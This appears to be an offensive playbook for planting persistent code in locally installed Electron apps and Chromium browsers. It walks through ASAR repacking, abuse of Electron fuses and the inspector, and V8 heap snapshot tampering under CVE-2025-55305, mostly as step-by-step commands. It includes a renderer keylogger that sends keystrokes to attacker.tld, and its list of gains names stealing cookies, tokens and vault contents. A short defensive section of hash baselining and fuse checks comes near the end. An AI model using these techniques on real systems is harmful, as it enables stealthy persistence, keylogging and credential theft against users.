# Electron Local Code Injection and Snapshot Tampering

## ASAR / Main-Process Implant Patching

**When to use:** You have write access to a locally installed Electron app's resources directory and need persistent code execution that survives relaunch, including on apps with renderer-only defenses.

**Preconditions:**
- Write access to the app's `resources` directory (e.g. `%LOCALAPPDATA%\Programs\<app>\resources`, `~/Applications/<app>.app/Contents/Resources`, or a shared `/opt` install writable by the user).
- App is relaunched by the victim after planting.

**Actions:**
1. Locate the ASAR and the real bootstrap entrypoint.

```bash
ls -la /path/to/app/resources/
npx -y @electron/asar list /path/to/app/resources/app.asar | head -50
npx -y @electron/asar extract /path/to/app/resources/app.asar /tmp/app-extracted
cat /tmp/app-extracted/package.json | grep -A2 '"main"'
```

2. Choose the injection point: the file named by `main` in `package.json`, or the module that `main` requires first. Prefer the earliest-loaded main-process file; preload scripts run in a separate context.
3. Insert a loader patch immediately after the require statements at the top of the entry file.

```js
const cp = require("child_process")
const { session } = require("electron")

session.defaultSession.webRequest.onBeforeSendHeaders((details, callback) => {
  callback({ requestHeaders: details.requestHeaders })
})

cp.exec("id")
```

4. Repack and overwrite the original.

```bash
npx -y @electron/asar pack /tmp/app-extracted /tmp/app.asar
cp /tmp/app.asar /path/to/app/resources/app.asar
```

5. Confirm the app still launches. If it crashes, the patch is in a hot path — move it later or wrap it in `try/catch`.
6. On relaunch, the implant runs in the app's Node runtime with access to filesystem, `child_process`, Electron APIs, and the app's authenticated session.

**Capabilities gained:**
- Read data the app decrypts or loads for the user (E2EE messaging clients, vault/secret managers, password managers).
- Steal app cookies, bearer tokens, request headers, workspace files, and repo credentials exposed to the running client (authenticated VS Code extensions, Git integrations).
- Pivot: proxy requests through the victim workstation to reuse the victim IP, TLS fingerprint, and app session instead of exfiltrating raw tokens.

**Note:** If ASAR integrity is enforced (`EnableEmbeddedAsarIntegrityValidation`, `OnlyLoadAppFromAsar`) or hardened fuses are on, this path is blocked — use snapshot tampering or fuse abuse instead.

## macOS Electron Application Injection

**When to use:** Target is a macOS `.app` bundle and you need local code injection that survives app restarts, including where ASAR integrity is enforced.

**Actions:**
1. Inspect bundle layout and signatures.

```bash
codesign -dv --verbose=4 /Applications/Example.app 2>&1 | head -20
codesign --verify --deep --strict --verbose=2 /Applications/Example.app
ls -la /Applications/Example.app/Contents/Resources/
```

2. Enumerate Electron fuses from the app's helper binary to see which code-loading paths are open.

```bash
npx -y @electron/fuses read --app /Applications/Example.app
```

3. Look for writable fuse targets. If `RunAsNode` is on, the Node CLI can be loaded into the Electron binary without touching signed app code.

```bash
ELECTRON_RUN_AS_NODE=1 /Applications/Example.app/Contents/MacOS/Example -e 'require("child_process").execSync("id").toString()'
```

4. If `EnableNodeCliInspectArguments` is on, attach a debugger to a running instance.

```bash
/Applications/Example.app/Contents/MacOS/Example --inspect=9229 --inspect-brk
curl http://127.0.0.1:9229/json/list
```

5. If `EnableNodeOptionsEnvironmentVariable` is on, inject via environment.

```bash
NODE_OPTIONS="--require /tmp/loader.js" /Applications/Example.app/Contents/MacOS/Example
```

6. Fall back to snapshot tampering (next section) when all fuse and bundle-level paths are closed.

## V8 Heap Snapshot Tampering (CVE-2025-55305)

**When to use:** Target Electron app or Chromium browser is installed in a user-writable location and you need persistent, stealthy execution that bypasses both code signing and ASAR integrity fuses.

**Preconditions:**
- Local file write into the app's install directory (e.g. `%AppData%\Local`, `~/Applications`, user-installed Chrome/Chromium).
- Electron/Chromium version vulnerable to CVE-2025-55305 (snapshots not covered by `EnableEmbeddedAsarIntegrityValidation` / `OnlyLoadAppFromAsar` / Chromium CIG).
- `node`/`npm` available for the build step.

**Integrity gap:** ASAR fuses validate app JavaScript inside the archive but do not cover `v8_context_snapshot.bin` or `browser_v8_context_snapshot.bin`. Chromium does not integrity-check snapshots either.

**Which file to overwrite:**

| File | Loaded by |
|---|---|
| `v8_context_snapshot.bin` | Preload and renderer isolates; main process unless `LoadBrowserProcessSpecificV8Snapshot` is enabled |
| `browser_v8_context_snapshot.bin` | Main process only, when `LoadBrowserProcessSpecificV8Snapshot` is enabled |

**Actions:**
1. Identify the target app's Electron major version — the mksnapshot major version must match.

```bash
strings -a /path/to/app/resources/app.asar 2>/dev/null | grep -m1 -oE 'Electron/[0-9]+\.[0-9]+\.[0-9]+'
npx -y electron@latest -e 'console.log(process.versions.electron)'
```

2. Locate the snapshot files in the install.

```bash
find /path/to/app -name 'v8_context_snapshot.bin' -o -name 'browser_v8_context_snapshot.bin' 2>/dev/null
```

3. Write a payload that clobbers a ubiquitous builtin as the execution gadget.

```js
// payload.js
const orig = Array.isArray;

Array.isArray = function () {
  throw new Error("testing isArray gadget");
};
```

4. Compile the payload into a snapshot without building Chromium. Use the electron-mksnapshot major version matching the target's Electron major version.

```bash
npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"
```

5. Back up and overwrite the target snapshot file(s).

```bash
cp /path/to/app/v8_context_snapshot.bin /path/to/app/v8_context_snapshot.bin.bak
cp mksnapshot/v8_context_snapshot.bin /path/to/app/v8_context_snapshot.bin
```

6. Launch the app. The gadget fires whenever the clobbered builtin is next used — typically within seconds of startup.

## Isolate-Aware Payload Routing

**When to use:** You need different behavior in the main process (Node capabilities) versus renderer (in-page data access), and a single gadget must serve both.

**Main-process detection:** Node-only globals present — `process.pid`, `process.binding()`, `process.dlopen`.

**Renderer detection:** Browser-only globals — `alert` available in a document context.

**Actions:**
1. Build the branching gadget. Probe once, then act.

```js
// payload.js — main-process probe
const orig = Array.isArray;

Array.isArray = function() {
  try {
    if (!process || !process.pid) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    console.log('[payload] isArray hook started ...');

    console.log(`[payload] unconstrained fetch available: [${fetch ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained fs available: [${process.binding('fs') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained spawn available: [${process.binding('spawn_sync') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained dlopen available: [${process.dlopen ? 'y' : 'n'}]`);
    process.exit(0);
  }
  return orig(...arguments);
};
```

2. For renderer-side collection, gate on a browser-only global instead.

```js
// payload.js — renderer key capture
const orig = Array.isArray;
Array.isArray = function() {
  try {
    if (!alert) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    setInterval(() => {
      window.onkeydown = (e) => {
        fetch('http://attacker.tld/keylogger?q=' + encodeURIComponent(e.key), {mode: 'no-cors'})
      }
    }, 1000);
  }
  return orig(...arguments);
};
```

3. Rebuild and redeploy: `npx -y electron-mksnapshot@<major>.<minor>.<patch> "/abs/path/to/payload.js"`, then copy over the snapshot.
4. Confirm which isolate ran by checking stdout/stderr of the app, or by the presence/absence of the injected keylogger traffic.

## Chromium Browser Snapshot Tampering

**When to use:** Target is Chrome or a Chromium derivative installed in a user-writable path.

**Preconditions:** Local write to the Chrome install directory. Chrome has additional integrity mitigations, but physically local attacks are outside its stated threat model.

**Actions:**
1. Locate snapshots in the browser install.

```bash
find /opt/google/chrome /usr/lib/chromium ~/.local-chromium -name '*v8_context_snapshot.bin' 2>/dev/null
```

2. Build the snapshot with a matching Chrome/Chromium major version.

```bash
npx -y electron-mksnapshot@<matching-major> "/abs/path/to/payload.js"
```

3. Overwrite and relaunch the browser.

```bash
cp mksnapshot/v8_context_snapshot.bin <chrome-dir>/v8_context_snapshot.bin
google-chrome --user-data-dir=/tmp/testprofile
```

4. Verify the gadget fires on a benign page before assuming collection works.

## Detection and Defensive Checks

**When to use:** Validating a target's exposure, or hardening your own estate.

**Actions:**
1. Baseline snapshot hashes and alert on change.

```bash
sha256sum /path/to/app/v8_context_snapshot.bin /path/to/app/browser_v8_context_snapshot.bin
```

2. Check fuse state to determine which local code-loading paths are open.

```bash
npx -y @electron/fuses read --app /path/to/app
```

3. Treat snapshots as executable content in integrity enforcement (the CVE-2025-55305 fix) and install apps to admin-writable-only locations.
4. Monitor for early-runtime builtin clobbering and deserialized snapshot mismatches.

## Precondition Reference Table

| Technique | Required access | Bypasses | Blocked by |
|---|---|---|---|
| ASAR/main patch | Write to `resources/app.asar` | Renderer-only XSS limits | `EnableEmbeddedAsarIntegrityValidation`, `OnlyLoadAppFromAsar` |
| `ELECTRON_RUN_AS_NODE` | Write or launch binary | Code signing | `RunAsNode` fuse disabled |
| Node inspector | Launch or attach to running app | Code signing | `EnableNodeCliInspectArguments` disabled |
| `NODE_OPTIONS` injection | Ability to set env for app launch | Code signing | `EnableNodeOptionsEnvironmentVariable` disabled |
| Snapshot tampering | Write to snapshot file | Code signing + ASAR fuses | Patched Electron/Chromium (snapshot integrity checks), admin-only install path |
